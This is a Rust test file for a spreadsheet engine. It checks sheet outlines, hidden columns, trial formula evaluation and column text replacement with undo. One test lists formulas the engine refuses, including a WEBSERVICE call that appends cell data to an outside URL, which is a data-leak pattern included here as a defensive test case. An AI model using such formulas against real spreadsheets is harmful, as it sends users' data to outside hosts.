use std::sync::Arc;

use rowcraft::{ColumnKind, EngineError, TextChange, WorkbookSession};

fn sales() -> Arc<WorkbookSession> {
    let session = WorkbookSession::new();
    let cells = [
        ("A1", "Sales 2026"),
        ("A3", "Date"),
        ("B3", "City"),
        ("C3", "Amount"),
        ("A4", "2026-12-01"),
        ("B4", "Dhaka"),
        ("C4", "100"),
        ("A5", "2026-12-02"),
        ("B5", "Dahka"),
        ("C5", "250"),
        ("A6", "2026-12-03"),
        ("B6", "Dahka"),
        ("C6", "50"),
    ];
    for (cell, input) in cells {
        session.execute("cell.set".into(), format!(r#"{{"cell": "{cell}", "input": "{input}"}}"#)).unwrap();
    }
    session
}

fn tried(formula: &str, format: &str) -> Result<rowcraft::FormulaTrial, EngineError> {
    sales().try_formula(formula.into(), 9, 0, format.into())
}

#[test]
fn an_outline_tells_headings_and_kinds_but_no_data() {
    let outline = &sales().outline()[0];
    assert_eq!((outline.heading_row, outline.first_row, outline.last_row), (Some(2), 3, 5));
    let columns: Vec<_> = outline.columns.iter().map(|column| (column.heading.as_str(), column.kind)).collect();
    assert_eq!(columns, [("Date", ColumnKind::Date), ("City", ColumnKind::Text), ("Amount", ColumnKind::Number)]);
}

#[test]
fn hidden_columns_and_sheets_stay_out_of_the_outline() {
    let session = sales();
    session.execute("home.hideColumns".into(), r#"{"cols": "B:B"}"#.into()).unwrap();
    assert_eq!(session.outline()[0].columns.len(), 2);
}

#[test]
fn a_formula_is_tried_without_changing_the_sheet() {
    assert_eq!(tried("=SUM(C4:C6)", "#,##0.00").unwrap().text, "400.00");
    assert_eq!(tried("=MAX(A4:A6)", "dd/mm/yyyy").unwrap().text, "03/12/2026");
    let missing = tried("=VLOOKUP(\"x\",B4:C6,2,FALSE)", "General").unwrap();
    assert_eq!((missing.text.as_str(), missing.is_error), ("#N/A", true));
}

#[test]
fn a_formula_that_reaches_outside_the_workbook_is_refused() {
    for formula in ["=WEBSERVICE(\"https://example.com/\"&C4)", "=1+IMAGE(\"https://example.com\")", "='[Other.xlsx]Sheet1'!A1", "=SUM(", "=SUM()"] {
        assert!(tried(formula, "General").is_err(), "{formula}");
    }
}

#[test]
fn a_column_s_texts_are_replaced_in_one_undo_step() {
    let session = sales();
    let texts: Vec<_> = session.column_texts(1, Some(2)).into_iter().map(|text| (text.text, text.cells)).collect();
    assert_eq!(texts, [("Dhaka".to_string(), 1), ("Dahka".to_string(), 2)]);
    let change = |to: &str| vec![TextChange { from: "Dahka".into(), to: to.into() }];
    assert_eq!(session.replace_column_texts(1, Some(2), change("=1+1")).unwrap(), 2);
    assert_eq!(session.cell_text(0, 5, 1).unwrap(), "=1+1");
    session.execute("edit.undo".into(), "{}".into()).unwrap();
    assert_eq!(session.replace_column_texts(1, Some(2), change("TRUE")).unwrap(), 2);
    assert_eq!(session.column_texts(1, Some(2))[1].text, "TRUE");
    session.execute("edit.undo".into(), "{}".into()).unwrap();
    assert_eq!(session.cell_text(0, 4, 1).unwrap(), "Dahka");
    assert_eq!(session.cell_text(0, 5, 1).unwrap(), "Dahka");
}
